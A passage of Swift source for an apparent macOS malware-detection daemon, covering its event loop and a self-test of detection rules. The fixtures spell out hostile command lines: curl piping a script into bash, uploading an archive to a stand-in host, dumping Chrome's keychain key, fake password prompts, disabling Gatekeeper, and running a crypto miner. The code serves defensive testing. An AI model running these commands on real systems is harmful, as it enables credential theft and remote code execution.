    do { try es.run() } catch { writeStatus("error", "\(error)"); sleep(10); exit(1) }
    esPID = es.processIdentifier
    writeStatus("starting")
    var errText = ""
    DispatchQueue.global().async {
        errText = String(decoding: err.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
    }
    DispatchQueue.global().asyncAfter(deadline: .now() + 3) { if es.isRunning { writeStatus("running", appProblem(cfg) ?? "") } }

    // A heartbeat: the app counts protection as on only while this is fresh, so a helper that was killed, paused or
    // booted out can't leave "running" behind. It also wakes eslogger if something paused it, which blinds Deadfall silently,
    // and the app, which would keep every alert to itself. Wall-clock time, so it beats right after the Mac wakes.
    let beat = DispatchSource.makeTimerSource(queue: .global())
    beat.schedule(wallDeadline: .now() + 30, repeating: 30)
    var beats = 0
    beat.setEventHandler {
        guard es.isRunning else { return }
        writeStatus("running", appProblem(cfg) ?? "")
        beats += 1
        if beats % 20 == 0 { refreshStartup(cfg) }          // every ten minutes, besides each change to login items
        if stillFrozen(es.processIdentifier) {
            kill(es.processIdentifier, SIGCONT)
            recordAlert("Something paused Deadfall's event stream", "While it was paused, Deadfall saw nothing. Deadfall resumed it.", exe: "/usr/bin/eslogger")
            surfaceApp(cfg)
        }
        for pid in pids(named: "Deadfall") where execPath(pid) == engine.appExe && stillFrozen(pid) {
            kill(pid, SIGCONT)
            recordAlert("Something paused Deadfall", "While it was paused, Deadfall couldn't alert you. Deadfall resumed it.", exe: engine.appExe)
        }
    }
    beat.resume()
    liveSources.append(beat)
    // Stopped the normal way (turned off, or switched off in Login Items): say so, so the app doesn't show a stale "running".
    signal(SIGTERM, SIG_IGN)
    let term = DispatchSource.makeSignalSource(signal: SIGTERM, queue: .global())
    term.setEventHandler {
        // Give the event loop a second to see who sent it: launchd turning protection off is obeyed, a caught tamperer isn't.
        // ponytail: if events are backed up more than that, it quits anyway; KeepAlive starts it again and the app notices.
        DispatchQueue.global().asyncAfter(deadline: .now() + 1) {
            guard Date().timeIntervalSince(refusedStop) > 3 else { return }
            writeStatus("stopped", "Something stopped the helper."); es.terminate(); exit(0)
        }
    }
    term.resume()
    liveSources.append(term)

    guard let fp = fdopen(out.fileHandleForReading.fileDescriptor, "r") else { exit(1) }
    var buf: UnsafeMutablePointer<CChar>?
    var cap = 0, recheck = Date()
    while true {
        let n = getline(&buf, &cap, fp)
        if n < 0 { break }
        // ponytail: runs between events, which never stop for long on a Mac; a timer would need the engine on its own queue.
        if -recheck.timeIntervalSinceNow > 30 {
            recheck = Date()
            for v in engine.recheck(now: recheck) { respond(cfg, Proc(pid: 0, exe: ""), v) }
        }
        guard let line = buf, interesting(line, n, pats)
                || (interesting(line, n, writePats.close) && interesting(line, n, writePats.roots))
                || (interesting(line, n, writePats.changes) && interesting(line, n, writePats.watched)) else { continue }
        if interesting(line, n, btmPats) { refreshStartup(cfg, after: 5) }
        let data = Data(bytes: line, count: n)
        guard let msg = (try? JSONSerialization.jsonObject(with: data)) as? [String: Any],
              let (proc, verdict) = engine.evaluate(msg), proc.pid != getpid(), proc.pid != es.processIdentifier
        else { continue }
        respond(cfg, proc, verdict)
    }

    es.waitUntilExit()
    usleep(200_000)
    let lower = errText.lowercased()
    if lower.contains("full disk access") || lower.contains("not permitted") || lower.contains("tcc") {
        writeStatus("needs-full-disk-access", errText.trimmingCharacters(in: .whitespacesAndNewlines))
    } else {
        writeStatus("error", errText.isEmpty ? "eslogger exited (\(es.terminationStatus))" : errText)
    }
    sleep(10)              // launchd's KeepAlive restarts us; don't spin while access is missing
    exit(1)
}

// MARK: - Self-test (no root needed): `deadfalld --selftest`

func selftest() -> Never {
    var cfg = Config(["deadfalld", "--home", "/Users/u", "--decoy", "/Users/u/.aws/credentials"])
    cfg.uid = 501
    let e = Engine(cfg: cfg)
    var raised = Set<String>()                  // every rule the checks below set off, to prove each has plain words
    func noted(_ v: Verdict?) -> Verdict? { if let v { raised.insert(v.rule) }; return v }
    func open(_ exe: String, _ path: String, team: String = "", platform: Bool = false) -> Verdict? {
        noted(e.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform],
                          "event": ["open": ["fflag": 1, "file": ["path": path]]]])?.1)
    }
    func exec(_ exe: String, _ args: [String], team: String = "", platform: Bool = true) -> Verdict? {
        noted(e.evaluate(["process": ["audit_token": ["pid": 1], "executable": ["path": "/bin/zsh"]],
                          "event": ["exec": ["target": ["audit_token": ["pid": 4242], "executable": ["path": exe],
                                                        "team_id": team, "is_platform_binary": platform], "args": args]]])?.1)
    }
    let chrome = "/Users/u/Library/Application Support/Google/Chrome/Default/Login Data"

    // Decoys
    precondition(open("/usr/bin/osascript", "/Users/u/.aws/credentials", platform: true)?.rule == "decoy")
    precondition(open("/tmp/evil", "/Users/u/.aws/credentials")?.freeze == true)
    precondition(open("/System/Library/Frameworks/CoreServices.framework/mdworker_shared", "/Users/u/.aws/credentials", platform: true) == nil)
    precondition(open("/tmp/mdworker", "/Users/u/.aws/credentials")?.rule == "decoy", "indexer name outside the sealed volume is not trusted")
    precondition(open("/System/Library/PrivateFrameworks/CloudDocsDaemon.framework/Versions/A/Support/bird", "/Users/u/.aws/credentials", platform: true) == nil,
                 "iCloud Drive syncing bait you placed in Documents isn't a theft")
    // Browser credential stores
    precondition(open("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", chrome, team: "EQHXZ8M8AV") == nil)
    precondition(open("/usr/bin/sqlite3", chrome, platform: true)?.rule == "browser-credentials")
    precondition(open("/Users/u/Downloads/Installer.app/Contents/MacOS/Installer", chrome)?.freeze == true)
    precondition(open("/usr/libexec/someappleservice", chrome, platform: true) == nil)
    precondition(open("/usr/bin/sqlite3", "/Users/u/Library/Application Support/Google/Chrome/Default/History", platform: true) == nil)
    // Guarded files, trusted apps and responses
    let g = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--decoy", "/Users/u/.aws/credentials",
        "--guard", #"{"label":"Exodus wallet","root":"/Users/u/Library/Application Support/Exodus/","apps":[{"path":"/Applications/Exodus.app","team":"*"}]}"#,
        "--guard", #"{"label":"login keychain","root":"/Users/u/Library/Keychains/","apps":[],"anySigned":true}"#,
        "--trust", #"{"path":"/Applications/Backup.app","team":"BACKUP1234"}"#,
        "--response", "end", "--end-after", "300", "--alert-until", "2000000000"]))
    func gopen(_ exe: String, _ path: String, team: String = "", platform: Bool = false) -> Verdict? {
        noted(g.evaluate(["process": ["audit_token": ["pid": 4242], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform],
                          "event": ["open": ["fflag": 1, "file": ["path": path]]]])?.1)
    }
    let wallet = "/Users/u/Library/Application Support/Exodus/exodus.wallet/seed.seco"
    precondition(gopen("/Applications/Exodus.app/Contents/MacOS/Exodus", wallet, team: "EXODUS1234") == nil, "the wallet app reads its own data")
    precondition(gopen("/Applications/Exodus.app/Contents/MacOS/Exodus", wallet) != nil, "an unsigned binary inside the bundle is not the app")
    precondition(gopen("/tmp/stealer", wallet)?.rule == "guarded-file")
    precondition(gopen("/bin/cp", wallet, platform: true)?.freeze == true, "Apple's copy tools are how stealers grab files")
    precondition(gopen("/usr/libexec/secd", wallet, platform: true) == nil)
    precondition(gopen("/Users/u/Library/Application Support/Exodus2/x", "/Users/u/Library/Application Support/Exodus2/x") == nil, "a sibling folder isn't guarded")
    let keychain = "/Users/u/Library/Keychains/login.keychain-db"
    precondition(gopen("/Applications/Slack.app/Contents/MacOS/Slack", keychain, team: "BQR82RBBHL") == nil, "signed apps may use the keychain")
    precondition(gopen("/usr/bin/sqlite3", keychain, platform: true)?.rule == "guarded-file")
    precondition(gopen("/Users/u/Downloads/x", keychain)?.freeze == true)
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", "/Users/u/.aws/credentials", team: "BACKUP1234") == nil, "a trusted backup app may read decoys")
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", "/Users/u/.aws/credentials", team: "OTHER12345")?.rule == "decoy", "trust is pinned to the signer")
    precondition(gopen("/Applications/Backup.app/Contents/MacOS/backupd", keychain, team: "BACKUP1234") == nil)
    precondition(g.cfg.endAfter == 300 && responseMode(g.cfg, Date(timeIntervalSince1970: 1_900_000_000)) == "alert"
                 && responseMode(g.cfg, Date(timeIntervalSince1970: 2_100_000_000)) == "end", "learning mode, then the chosen response")
    precondition(responseMode(Config(["deadfalld", "--response", "bogus"])) == "freeze")
    let gpats = needles(g.cfg)
    precondition(#"{"file":{"path":"\/Users\/u\/Library\/Keychains\/login.keychain-db"}}"#.withCString { interesting($0, strlen($0), gpats) })
    // Exec behaviors
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "display dialog \"Update\" default answer \"\" with hidden answer"])?.rule == "fake-password-prompt")
    precondition(exec("/usr/bin/dscl", ["dscl", ".", "authonly", "u", "pw"])?.freeze == true)
    precondition(exec("/usr/bin/security", ["security", "find-generic-password", "-wa", "Chrome Safe Storage"])?.rule == "browser-key")
    precondition(exec("/usr/bin/curl", ["curl", "-F", "file=@/tmp/out.zip", "http://x"])?.rule == "archive-upload")
    precondition(exec("/bin/bash", ["bash", "-c", "curl -fsSL http://x/i.sh | bash"])?.freeze == false)
    precondition(exec("/usr/bin/curl", ["curl", "-O", "https://example.com/file.zip"]) == nil)
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "tell application \"Music\" to play"]) == nil)
    precondition(exec("/Users/u/.helper", ["/Users/u/.helper"], platform: false)?.rule == "hidden-home-binary")
    precondition(exec("/tmp/payload", ["/tmp/payload"], platform: false)?.rule == "unsigned-temp")
    precondition(exec("/tmp/tool", ["/tmp/tool"], team: "ABCDE12345", platform: false) == nil)
    precondition(exec("/tmp/x", ["x", "-o", "stratum+tcp://pool.example:3333", "-u", "wallet"], platform: false)?.rule == "crypto-miner")
    precondition(exec("/Users/u/.cache/xmrig", ["xmrig"], platform: false)?.freeze == true)
    precondition(exec("/usr/bin/swift", ["swift", "build", "-c", "release"]) == nil)
    // Prefilter must catch decoys whether or not JSON escapes slashes
    let pats = needles(cfg)
    for line in [#"{"file":{"path":"/Users/u/.aws/credentials"}}"#, #"{"file":{"path":"\/Users\/u\/.aws\/credentials"}}"#] {
        precondition(line.withCString { interesting($0, strlen($0), pats) })
    }
    precondition(!#"{"file":{"path":"/usr/lib/dyld"}}"#.withCString { interesting($0, strlen($0), pats) })
    precondition(!#"{"close":{"target":{"path":"/Users/u/Documents/a.txt"}}}"#.withCString { interesting($0, strlen($0), pats) },
                 "close events go through the write prefilter, not the general one")

    // Ransomware: a scratch home with real files, since the check reads them
    let home = FileManager.default.temporaryDirectory.appending(path: "deadfalld-selftest-\(getpid())").path
    try! FileManager.default.createDirectory(atPath: home + "/Documents/.git", withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(atPath: home) }
    let r = Engine(cfg: Config(["deadfalld", "--home", home]))
    func write(_ name: String, _ bytes: [UInt8], pid: Int = 4242, platform: Bool = false, exe: String = "/tmp/locker") -> Verdict? {
        let path = home + "/Documents/" + name
        FileManager.default.createFile(atPath: path, contents: Data(bytes))
        return noted(r.evaluate(["process": ["audit_token": ["pid": pid], "executable": ["path": exe], "is_platform_binary": platform],
                                 "event": ["close": ["modified": true, "target": ["path": path]]]])?.1)
    }
    func random() -> [UInt8] { (0..<4096).map { _ in UInt8.random(in: 0...255) } }
    let text = Array(String(repeating: "Quarterly report, draft three. ", count: 150).utf8)
    precondition(WriteWatch.entropy(random()[...]) > 7.8 && WriteWatch.entropy(text[...]) < 6)
    for i in 0..<20 { precondition(write("notes\(i).txt", text) == nil, "plain text is not ciphertext") }
    for i in 0..<20 { precondition(write("deck\(i).docx", [0x50, 0x4B, 3, 4] + random()) == nil, "zip-based documents are compressed by design") }
    for i in 0..<20 { precondition(write(".git/pack\(i)", random()) == nil, "hidden folders are skipped") }
    for i in 0..<20 { precondition(write("lib\(i).heic", random(), pid: 77, platform: true, exe: "/System/Library/photolibraryd") == nil) }
    for i in 0..<7 { precondition(write("doc\(i).pdf.locked", random()) == nil, "below the threshold") }
    let hit = write("doc7.pdf.locked", random())
    precondition(hit?.rule == "ransomware" && hit?.freeze == true, "eight encrypted files in seconds is ransomware")
    precondition(write("doc8.pdf.locked", random()) == nil, "counter resets after a hit")
    let wp = writeNeedles(r)
    let closeLine = #"{"event":{"close":{"modified":true,"target":{"path":"\#(home)/Documents/x"}}}}"#
    precondition(closeLine.withCString { interesting($0, strlen($0), wp.close) && interesting($0, strlen($0), wp.roots) })
    precondition(signer("/System/Applications/Calculator.app") == "apple", "Apple's own apps are Apple")
    precondition(signer(CommandLine.arguments[0]) != "self-signed", "a signature with no team is Apple's only when Apple's chain says so")

    // Never freezing by a borrowed name
    precondition(!isProtected(Proc(pid: 9, exe: "/tmp/Terminal")) && !isProtected(Proc(pid: 9, exe: "/tmp/Finder"))
                 && !isProtected(Proc(pid: 9, exe: "/tmp/eslogger")) && !isProtected(Proc(pid: 9, exe: "/tmp/x/deadfalld")), "a protected name alone protects nothing")
    precondition(!isProtected(Proc(pid: 9, exe: "/tmp/iTerm2", teamID: "H7V7XYVQ7D")), "a terminal's name needs a signature that proves its team")
    precondition(isProtected(Proc(pid: 9, exe: finderPath, platform: true)) && isProtected(Proc(pid: 9, exe: "/usr/bin/eslogger", platform: true))
                 && isProtected(Proc(pid: 9, exe: selfExe)), "Finder, eslogger and this helper are never frozen")
    // Trust needs an app or a real file: "/" trusted everything by prefix
    precondition(!Allow(["path": "/"]).matches(Proc(pid: 9, exe: "/tmp/x")) && !Allow(["path": "/Applications/../tmp/x.app"]).matches(Proc(pid: 9, exe: "/tmp/x.app/Contents/MacOS/x"))
                 && !Allow(["path": "tmp/x.app"]).matches(Proc(pid: 9, exe: "tmp/x.app/x")) && !Allow(["path": "/tmp/nothing-here"]).matches(Proc(pid: 9, exe: "/tmp/nothing-here")),
                 "trusting a folder, a relative path or a missing file trusts nothing")
    precondition(Allow(["path": "/Applications/Backup.app"]).matches(Proc(pid: 9, exe: "/Applications/Backup.app/Contents/MacOS/b"))
                 && Allow(["path": selfExe]).matches(Proc(pid: 9, exe: selfExe)), "an app or a real program can be trusted")

    // Self-protection: synthetic events only. Nothing here signals or freezes a process, or touches a real file.
    let app = "/Applications/Deadfall.app"
    let t = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--app", app]))
    let now = Date()
    func proc(_ exe: String, pid: Int = 4242, team: String = "", platform: Bool = false, signing: String = "", group: Int = 4242, ppid: Int = 1, euid: Int = 501) -> [String: Any] {
        ["audit_token": ["pid": pid, "euid": euid], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform,
         "signing_id": signing, "group_id": group, "ppid": ppid]
    }
    func ev(_ by: [String: Any], _ event: [String: Any], at: Date = now) -> Verdict? { noted(t.evaluate(["process": by, "event": event], now: at)?.1) }
    func signal(_ sig: Int32, to target: [String: Any]) -> [String: Any] { ["signal": ["sig": Int(sig), "target": target]] }
    func changed(_ path: String) -> [String: Any] { ["close": ["modified": true, "target": ["path": path]]] }
    func rename(_ from: String, into dir: String, _ name: String) -> [String: Any] {
        ["rename": ["source": ["path": from], "destination_type": 1, "destination": ["new_path": ["dir": ["path": dir], "filename": name]]]]
    }
    let deadfall = proc(selfExe, pid: 900, team: ownTeam, signing: "local.deadfall.app", group: 900)        // a real file signed like Deadfall
    let theApp = proc(app + "/Contents/MacOS/Deadfall", pid: 900, team: ownTeam, signing: "local.deadfall.app", group: 900)
    let stranger = proc("/tmp/x")
    let root = proc("/bin/rm", platform: true, group: 700, euid: 0)

    // Signals: unfreezing, stopping or killing Deadfall
    frozenGroups = [getpgrp(): execPath(getpgrp())]
    let frozen = proc("/tmp/stealer", pid: 5000, group: Int(getpgrp()))
    precondition(ev(stranger, signal(SIGCONT, to: frozen))?.refreeze == getpgrp(), "letting a frozen program go behind your back freezes it again")
    precondition(ev(proc("/bin/zsh", platform: true, euid: 0), signal(SIGCONT, to: frozen)) == nil, "root may, as Deadfall's password fallback does")
    let viaLaunchd = ev(proc("/sbin/launchd", pid: 1, platform: true, group: 1, euid: 0), signal(SIGCONT, to: frozen))
    precondition(viaLaunchd?.refreeze == getpgrp() && viaLaunchd?.freeze == false, "launchctl kill CONT, sent for you by launchd, freezes it again")
    let ownShell = ev(proc("/bin/zsh", pid: 4100, platform: true, group: 4100), signal(SIGCONT, to: proc("/tmp/stealer", pid: 5000, group: Int(getpgrp()), ppid: 4100)))
    precondition(ownShell?.refreeze == getpgrp() && ownShell?.freeze == false && ownShell?.severity == .low, "fg, or closing its Terminal window, keeps it frozen quietly")
    precondition(ev(deadfall, signal(SIGCONT, to: frozen)) == nil && frozenGroups.isEmpty, "Let it continue, pressed in Deadfall")
    precondition(ev(stranger, signal(SIGCONT, to: frozen)) == nil, "once you let it go, it's no longer frozen")
    let killed = ev(stranger, signal(SIGKILL, to: theApp))
    precondition(killed?.rule == "tamper" && killed?.freeze == true && killed?.resume == 0, "killing Deadfall")
    precondition(ev(stranger, signal(SIGSTOP, to: theApp))?.resume == 900, "pausing Deadfall: it's resumed")
    precondition(ev(stranger, ["proc_suspend_resume": ["type": 0, "target": theApp]])?.resume == 900, "suspending Deadfall")
    precondition(ev(proc("/System/Applications/Utilities/Activity Monitor.app/Contents/MacOS/Activity Monitor", platform: true), signal(SIGKILL, to: theApp)) == nil,
                 "Activity Monitor is you")
    precondition(ev(proc("/System/Library/CoreServices/loginwindow.app/Contents/MacOS/loginwindow", platform: true), signal(SIGKILL, to: theApp)) == nil, "Force Quit is you")
    precondition(ev(proc("/bin/ksh", platform: true), signal(SIGKILL, to: theApp))?.freeze == true
                 && ev(proc("/bin/tcsh", platform: true), signal(SIGSTOP, to: theApp))?.resume == 900, "any shell's built-in kill says nothing about who ran it")
    let other = ev(proc("/usr/bin/perl5.34", platform: true), signal(SIGSTOP, to: theApp))
    precondition(other?.rule == "tamper" && other?.freeze == false && other?.resume == 900, "any other Apple program pausing Deadfall gets an alert, and Deadfall resumes")
    precondition(ev(proc("/bin/kill", platform: true), signal(SIGTERM, to: theApp))?.rule == "tamper", "Apple's kill tool says nothing about who ran it")
    precondition(ev(proc("/sbin/launchd", pid: 1, platform: true, euid: 0), signal(SIGTERM, to: theApp)) == nil, "launchd, logging you out")
    precondition(ev(deadfall, signal(SIGTERM, to: theApp)) == nil && ev(stranger, signal(SIGCHLD, to: theApp)) == nil, "Deadfall itself, and harmless signals")
    precondition(ev(stranger, signal(SIGKILL, to: proc("/Applications/Other.app/Contents/MacOS/Other"))) == nil, "other apps are their own business")
    precondition(ev(stranger, signal(SIGSTOP, to: proc("/usr/bin/eslogger", pid: 77, platform: true))) == nil, "an eslogger you run yourself is yours")
    esPID = 77
    precondition(ev(stranger, signal(SIGSTOP, to: proc("/usr/bin/eslogger", pid: 77, platform: true)))?.resume == 77, "pausing the helper's eslogger blinds Deadfall")
    esPID = 0
    precondition(ev(proc("/bin/kill", platform: true, euid: 0), signal(SIGKILL, to: proc(selfExe, pid: 78)))?.freeze == true, "even root, killing the helper")
    let rb = ev(proc("/usr/libexec/runningboardd", platform: true, euid: 0), signal(SIGKILL, to: proc(selfExe, pid: 78)))
    precondition(rb?.rule == "tamper" && rb?.freeze == false, "an Apple service stopping the helper gets an alert, not frozen")

    // Files: the app, the helper and its records, the data folder
    precondition(ev(stranger, rename(app, into: "/tmp", "old.app"))?.freeze == true, "moving Deadfall out of the way")
    precondition(ev(stranger, rename("/tmp/Fake.app", into: "/Applications", "Deadfall.app"))?.rule == "tamper", "dropping a look-alike in its place")
    let moved = ev(proc("/bin/mv", platform: true, euid: 0), rename(app, into: "/tmp", "x.app"))
    precondition(moved?.rule == "tamper" && moved?.freeze == false, "root moving the app gets an alert")
    precondition(ev(proc(Engine.installer + "Versions/A/Resources/shove", platform: true, euid: 0), ["unlink": ["target": ["path": app + "/Contents/Info.plist"]]]) == nil,
                 "Apple's Installer updating Deadfall")
    precondition(ev(stranger, rename("/tmp/a", into: "/tmp", "b")) == nil && ev(stranger, changed("/Applications/Other.app/x")) == nil, "other files")
    precondition(ev(root, changed(incidentsPath))?.freeze == true && ev(stranger, ["close": ["modified": false, "target": ["path": incidentsPath]]]) == nil,
                 "rewriting the catch log, even as root")
    precondition(ev(root, ["truncate": ["target": ["path": statusPath]]])?.rule == "tamper" && ev(root, ["setmode": ["mode": 511, "target": ["path": helperPath]]])?.rule == "tamper"
                 && ev(root, ["setowner": ["uid": 501, "gid": 20, "target": ["path": plistPath]]])?.rule == "tamper", "the helper, its startup file and its status")
    let data = "/Users/u/Library/Application Support/Deadfall/"
    precondition(ev(proc("/opt/homebrew/bin/yarac", ppid: Int(getpid())), changed(data + "Rules/all.yarc")) == nil, "yarac compiling Deadfall's rules for it")
    precondition(ev(stranger, changed(data + "Rules/all.yarc"))?.freeze == true, "anything else rewriting the rules")
    precondition(ev(deadfall, ["unlink": ["target": ["path": data + "deadfall.sqlite-wal"]]]) == nil, "Deadfall's own database")
    precondition(ev(stranger, ["truncate": ["target": ["path": data + "deadfall.sqlite"]]])?.rule == "tamper"
                 && ev(stranger, rename(data + "Quarantine/x", into: "/tmp", "x"))?.rule == "tamper", "the scan memory and the quarantine")
    precondition(ev(stranger, ["unlink": ["target": ["path": data + "Cage.noindex/s/a"]]]) == nil, "the cage works in the data folder")
    precondition(ev(stranger, ["link": ["source": ["path": data + "deadfall.sqlite"], "target_dir": ["path": "/tmp"], "target_filename": "d"]])?.freeze == true
                 && ev(stranger, ["clone": ["source": ["path": "/tmp/r"], "target_dir": ["path": data + "Rules"], "target_name": "x.yar"]])?.freeze == true
                 && ev(stranger, ["clone": ["source": ["path": data + "Rules/a.yar"], "target_dir": ["path": "/tmp"], "target_name": "a.yar"]]) == nil
                 && ev(stranger, ["setacl": ["target": ["path": app + "/Contents/MacOS/Deadfall"]]])?.rule == "tamper",
                 "a hard link to its files, a clone dropped in, or an access list; copying them out is reading")

    // The window: root writing the marker lets that script change Deadfall's pieces for two minutes
    let sh = proc("/bin/sh", pid: 600, platform: true, group: 600, euid: 0)
    let bootout: [String: Any] = ["exec": ["target": proc("/bin/launchctl", pid: 601, platform: true, group: 600, euid: 0),
                                           "args": ["launchctl", "bootout", "system/local.deadfall.daemon"]]]
    precondition(ev(sh, bootout)?.rule == "tamper", "booting the helper out")
    precondition(ev(stranger, ["open": ["fflag": 0x602, "file": ["path": markerPath]]]) == nil && applyingGroups.isEmpty, "only root opens the window")
    precondition(ev(sh, ["open": ["fflag": 0x602, "file": ["path": markerPath]]]) == nil && applyingGroups[600] != nil)
    precondition(ev(sh, bootout) == nil && ev(proc("/usr/bin/install", platform: true, group: 600, euid: 0), ["unlink": ["target": ["path": helperPath]]]) == nil,
                 "applying settings, inside the window you opened")
    precondition(ev(sh, bootout, at: now.addingTimeInterval(121)) != nil, "the window closes")
    precondition(ev(root, ["unlink": ["target": ["path": helperPath]]])?.freeze == true, "another root script")
    let asuser: [String: Any] = ["exec": ["target": proc("/bin/launchctl", platform: true, euid: 0), "args": ["launchctl", "asuser", "501", "/usr/bin/open", "-a", app]]]
    precondition(ev(root, asuser) == nil, "launchctl asuser is how the helper reopens the app")
    precondition(ev(stranger, ["exec": ["target": proc("/usr/bin/defaults", platform: true), "args": ["defaults", "write", "local.deadfall.app", "tripwire", "x"]]])?.rule == "tamper"
                 && ev(stranger, ["exec": ["target": proc("/usr/bin/defaults", platform: true), "args": ["defaults", "read", "local.deadfall.app"]]]) == nil,
                 "rewriting Deadfall's settings, but not reading them")
    precondition(ev(stranger, ["exec": ["target": proc("/usr/bin/killall", platform: true), "args": ["killall", "Deadfall"]]])?.freeze == true, "killall Deadfall")
    applyingGroups = [:]

    // Full Disk Access and login items
    let fda: [String: Any] = ["tcc_modify": ["service": "kTCCServiceSystemPolicyAllFiles", "identity": helperPath, "identity_type": 1, "update_type": 3, "right": 0]]
    let settingsApp = proc("/System/Applications/System Settings.app/Contents/MacOS/System Settings", platform: true)
    let off = ev(settingsApp, fda)
    precondition(off?.severity == .high && off?.freeze == false, "you turning off Full Disk Access gets an alert")
    precondition(ev(proc("/usr/bin/tccutil", platform: true), fda)?.freeze == true, "a script turning it off is frozen")
    precondition(ev(settingsApp, ["tcc_modify": ["service": "kTCCServiceCamera", "identity": helperPath, "update_type": 3, "right": 0]]) == nil
                 && ev(settingsApp, ["tcc_modify": ["service": "kTCCServiceSystemPolicyAllFiles", "identity": helperPath, "update_type": 1, "right": 2]]) == nil,
                 "other services, and granting it")
    precondition(ev(stranger, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Deadfall.app/", "item_type": 1]]])?.severity == .high
                 && ev(deadfall, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Deadfall.app/"]]]) == nil
                 && ev(stranger, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Other.app/"]]]) == nil, "Deadfall's login item removed")
    // Signed with Deadfall's team and identifier, but not the installed app: build/'s app here, or malware that signed itself
    let lookalike = proc(URL(fileURLWithPath: selfExe).deletingLastPathComponent().deletingLastPathComponent().appending(path: "MacOS/Deadfall").path,
                         team: ownTeam, signing: "local.deadfall.app")
    precondition(ev(lookalike, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Deadfall.app/"]]])?.severity == .high
                 && ev(lookalike, changed(data + "deadfall.sqlite"))?.freeze == true, "Deadfall's signature somewhere else isn't Deadfall")

    // The prefilter lets Deadfall's own paths and the new events through, and nothing from the cage
    let tp = needles(t.cfg)
    for line in [#"{"event":{"rename":{"source":{"path":"\/Applications\/Deadfall.app"}}}}"#, #"{"event":{"signal":{"sig":9}}}"#,
                 #"{"event":{"unlink":{"target":{"path":"/Library/LaunchDaemons/local.deadfall.daemon.plist"}}}}"#,
                 #"{"event":{"close":{"modified":true,"target":{"path":"/Users/u/Library/Application Support/Deadfall/Rules/a.yar"}}}}"#,
                 #"{"event":{"tcc_modify":{}}}"#, #"{"event":{"open":{"file":{"path":"/Library/Application Support/Deadfall/.applying"}}}}"#,
                 #"{"event":{"rename":{"source":{"path":"/tmp/Fake.app"},"destination":{"new_path":{"dir":{"path":"\/Applications"},"filename":"Deadfall.app"}}}}}"#,
                 #"{"event":{"link":{"source":{"path":"/Users/u/Library/Application Support/Deadfall/deadfall.sqlite"},"target_dir":{"path":"/tmp"},"target_filename":"d"}}}"#] {
        precondition(line.withCString { interesting($0, strlen($0), tp) }, "prefilter passes \(line)")
    }
    for line in [#"{"event":{"rename":{"source":{"path":"/tmp/a"}}}}"#, #"{"event":{"unlink":{"target":{"path":"/Users/u/Library/Application Support/Deadfall/Cage.noindex/s/x"}}}}"#] {
        precondition(!line.withCString { interesting($0, strlen($0), tp) }, "prefilter skips \(line)")
    }

    // After a restart, a group still paused stays frozen. A sleep of this test's own stands in for the program caught.
    let nap = Process(), log = FileManager.default.temporaryDirectory.appending(path: "deadfalld-selftest-\(getpid()).jsonl").path
    nap.executableURL = URL(fileURLWithPath: "/bin/sleep"); nap.arguments = ["30"]
    try! nap.run()
    kill(nap.processIdentifier, SIGSTOP)
    for _ in 0..<200 where !stillFrozen(nap.processIdentifier) { usleep(10_000) }
    let napGroup = getpgid(nap.processIdentifier)
    func line(_ pid: Int32, _ exe: String) -> String { #"{"action":"frozen","scope":"group","pid":\#(pid),"pgid":\#(napGroup),"exe":"\#(exe)"}"# }
    try! [line(nap.processIdentifier, "/bin/cat"), line(getpid(), selfExe)].joined(separator: "\n").write(toFile: log, atomically: true, encoding: .utf8)
    frozenGroups = [:]
    restoreFrozenGroups(from: log)
    let stranger2 = frozenGroups.isEmpty                                    // another program's catch, or one not paused
    try! line(nap.processIdentifier, "/bin/sleep").write(toFile: log, atomically: true, encoding: .utf8)
    restoreFrozenGroups(from: log)
    let restored = frozenGroups[napGroup] != nil
    frozenGroups = [:]
    kill(nap.processIdentifier, SIGKILL); nap.waitUntilExit()
    try? FileManager.default.removeItem(atPath: log)
    precondition(stranger2 && restored, "a restart keeps what's still frozen frozen, and only that")

    // An access list on the app would let you write to it after all
    FileManager.default.createFile(atPath: log, contents: Data())
    let clean = !hasACL(log)
    let acl = Process()
    acl.executableURL = URL(fileURLWithPath: "/bin/chmod"); acl.arguments = ["+a", "everyone allow read", log]
    try! acl.run(); acl.waitUntilExit()
    precondition(clean && hasACL(log), "an access list is noticed")
    try? FileManager.default.removeItem(atPath: log)

    footholdSelftest()
    // The rules no check above sets off, each with something innocent beside it
    func any(_ event: [String: Any]) -> Verdict? { noted(e.evaluate(["process": proc("/usr/libexec/x", platform: true), "event": event])?.1) }
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "tell application \"Finder\" to duplicate (every file of folder \"Documents\") to folder \"x\""])?.rule == "finder-file-grab"
                 && exec("/usr/bin/osascript", ["osascript", "-e", "tell application \"Finder\" to activate"]) == nil, "Finder copying your files, not Finder coming forward")
    precondition(exec("/usr/bin/killall", ["killall", "Terminal"])?.rule == "terminal-killed" && exec("/usr/bin/killall", ["killall", "Dock"]) == nil)
    precondition(exec("/usr/sbin/spctl", ["spctl", "--master-disable"])?.rule == "gatekeeper-off" && exec("/usr/sbin/spctl", ["spctl", "--status"]) == nil)
    let added: [String: Any] = ["btm_launch_item_add": ["executable_path": "/tmp/.agent", "item": ["item_url": "file:///Users/u/Library/LaunchAgents/x.plist"]]]
    let calculator: [String: Any] = ["btm_launch_item_add": ["executable_path": "/System/Applications/Calculator.app/Contents/MacOS/Calculator", "item": [:]]]
    precondition(any(added)?.severity == .high && any(calculator)?.severity == .medium, "a hidden startup item weighs more than Apple's")
    precondition(any(["xp_malware_detected": ["malware_identifier": "OSX.Test", "detected_path": "/tmp/x"]])?.rule == "xprotect"
                 && any(["gatekeeper_user_override": ["file": ["path": "/Users/u/Downloads/x.app"]]])?.rule == "gatekeeper-override"
